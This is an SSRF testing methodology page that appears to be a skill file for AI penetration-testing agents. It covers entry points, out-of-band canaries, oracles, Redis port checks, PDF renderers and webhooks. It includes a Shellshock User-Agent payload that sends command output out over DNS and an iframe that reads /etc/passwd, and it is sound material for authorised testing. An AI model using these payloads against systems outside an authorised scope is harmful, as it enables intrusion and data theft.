# SSRF — Detection & Entry-Point Vectors

## Where to inject

Any HTTP method and any input location — headers and cookies included. Candidates: any parameter naming a URL, hostname, file path, or resource identifier, and any feature described as "import from URL", "webhook", "callback", "fetch preview", "validate link", or "server-side screenshot". Inventory them from the app's own vocabulary: docs pages, admin settings ("endpoint URL", "status page"), API specs (`web-api` recon), and JS bundles (search for `fetch(`, `axios`, `request(` with a user-controlled variable).

## Entry-point families, richest first

| Family | Typical surface | Notes |
|---|---|---|
| **Import/sync features** | "import from URL", RSS/feed fetch, avatar-from-URL, media proxy | designed to fetch attacker-supplied URLs |
| **Webhooks & callbacks** | app config pages accepting a notification URL | fire on demand (trigger the event) |
| **HTML→PDF/preview renderers** | invoice/report generation, link preview cards, screenshot services | render engine resolves embedded refs (below): file read + internal GET in one sink |
| **XML/JSON pipelines** | any parser configured to resolve external refs (XXE: `web-injection-xml`) | same primitive, XML entry point |
| **File-path params** | `?template=`, `?include=`, `?page=` with path-like values | `file://` scheme or path-based read |
| **Health/status/config endpoints** | admin URLs the app fetches itself | pre-authenticated internal targets |

## OOB oracle workflow

1. **Get a canary domain** — an approved Burp Collaborator (Pro) or interactsh service. **Operator-provisioned:** `interactsh-client`; check `command -v interactsh-client` and, if missing, hand back the exact prerequisite (the client executable on the pod's PATH and an approved service). Workers never install it (`rules/core.md` §5). An existing self-hosted listener on a harness-allocated port is an alternative for HTTP-only confirmation; a DNS-capable canary shows resolution when HTTP egress is filtered.
2. **Inject the canary everywhere a URL-shaped value fits** — `http://<canary>`, `https://`, and scheme-less `//<canary>`. One hit = sink confirmed and entry point identified.
3. **Read the hit's shape**: an HTTP hit identifies the client (User-Agent, TLS fingerprint — often the language's default client, which names the library and its URL-parsing quirks for `filter-bypass.md`); a DNS-only hit (no TCP) indicates a resolve-then-maybe-fetch pipeline — useful for DNS-rebinding planning; an LDAP/SMB hit (error string or canary probe listing) indicates a scheme-converting sink.
4. **Interleave the oracle** with target-side requests during exploitation: every escalation step ends with a canary confirmation, so "no result" is distinguishable from "the fetch never happened".

**Payload in a forwarded header**: a fetch that copies your `User-Agent` or `Referer` (read the canary's HTTP hit) delivers them to the internal host. Against an old Bash behind CGI, send `User-Agent: () { :; }; /usr/bin/nslookup $(whoami).<canary>` while the fetched URL (often the `Referer`) walks the internal range: the label of the DNS hit is the command's output. The walk is a `noise` sweep; run one harmless command, on in-scope hosts only.

## Response-diff: fetch vs echo

Before building impact claims, determine whether the sink **echoes** the fetched response (renders it into a page, PDF, or API result) or is **blind**:

- Send the sink `http://<canary>/echo-test` with a distinctive path, and separately host a page returning a unique marker (`SSRF-MARKER-<random>`) on your listener (if reachable); a marker in the response body = **echo** — extraction is direct (read internal pages straight into the response), and the XSS upgrade in `schemes-escalation.md` is live.
- If blind, extraction needs either an error oracle (see below) or an exfil channel (timing, or a second SSRF hop from the internal target back out).
- **Error-oracle discrimination**: a fetch to an open port vs closed port on a host you control often changes the app's error envelope or timing — that boolean is enough for internal port scanning and often for reading responses bit-by-bit via error/no-error on service-native payloads (e.g. an HTTP-returning vs connection-refusing internal endpoint). An answer shows an open port; an error shows a closed one only once the next section has ruled out a service that hung up.
- Timing is the last oracle: a fetch to your controlled `sleep`-holding endpoint (an endpoint that delays N seconds before responding) vs an immediate one — a consistent delta is a coarse but usable channel. Do not lean on timing where a single request per bit is unbounded — bound it per `rules/core.md` §4. Paired measurement and whether a header's host is resolved at all: `skill_ref('web-methodology', 'tooling-and-fuzzing')`, "Timing oracles".

## A port that reads as closed

One error may stand for two things: nothing listens, or a service took the connection and ended it because an HTTP request is not its protocol. Redis does so by design. It reads the request line by line as commands and closes the connection at one that opens with `Host:` or `POST` (`securityWarningCommand` in its source), so the fetcher gets an empty reply, or a line such as `-ERR …` or `-NOAUTH …` that is no HTTP. A generic "could not fetch" then reads the same as for a closed port.

Take as the control a port of the same host that nothing should listen on (a high, odd number), and compare in this order, for the ports the application or its stack makes likely (6379 beside a cache or a queue):

1. **The words of the error**, in the reply, a log or a stored job result. Closed: `Connection refused`, `ECONNREFUSED`, curl's 7. Hung up: `Remote end closed connection without response`, `other side closed`, `Empty reply from server` (curl's 52), `BadStatusLine`, `HTTP/0.9`.
2. **The same port as `https://`**, once. A closed port fails as fast as before. A service that waits for the end of a line, Redis among them, mostly holds the TLS greeting until the fetcher gives up, so an error that takes the fetcher's whole timeout is an open port. A firewall that drops the packets is as slow for `http://` too.
3. **A scheme that sends no `Host:` line**, where the fetcher takes one: `dict://HOST:6379/PING` brings `+PONG` or `-NOAUTH` from Redis, and the error of the control from a closed port (`schemes-escalation.md`).

Where all that was tried equals the control, or the fetcher takes `http://` alone and shows one error, the two are not told apart. The port is then an open question and never "closed": write which of the three was tried, what came back, and the next try, a scheme of `schemes-escalation.md` the fetcher was not asked with or a redirect to one from a page you serve.

## PDF-generator vector

If the app converts uploaded/submitted content to PDF, HTML elements resolved during rendering can trigger SSRF/local file read even without a dedicated URL parameter:
```html
<iframe src="file:///etc/passwd" width="400" height="400">
```
CSS `url()`, `<img>`, `<base>`, and `<script>` src values are equally worth testing. Read the produced PDF as an artifact (`pdftotext`; verify with `command -v`): local-file and internal-page content land in the text layer even when the viewer renders them blank. For blind renderers, an OOB canary in `<img src>` confirms the engine resolves external refs. An office document converted to PDF: `skill_ref('web-injection-other', 'document-media-exiftool-office-pdf')` § A spreadsheet that loads its data source on conversion.

## Webhook/callback specifics

Webhooks are the cleanest blind vector: configure the target URL, then trigger the event that fires it. The fetch carries app-controlled headers (sometimes auth tokens meant for the destination; a token leaking to your canary is its own finding). A "test connection" validator is a fetch-on-demand primitive; test it with canary URLs at every scheme it accepts.
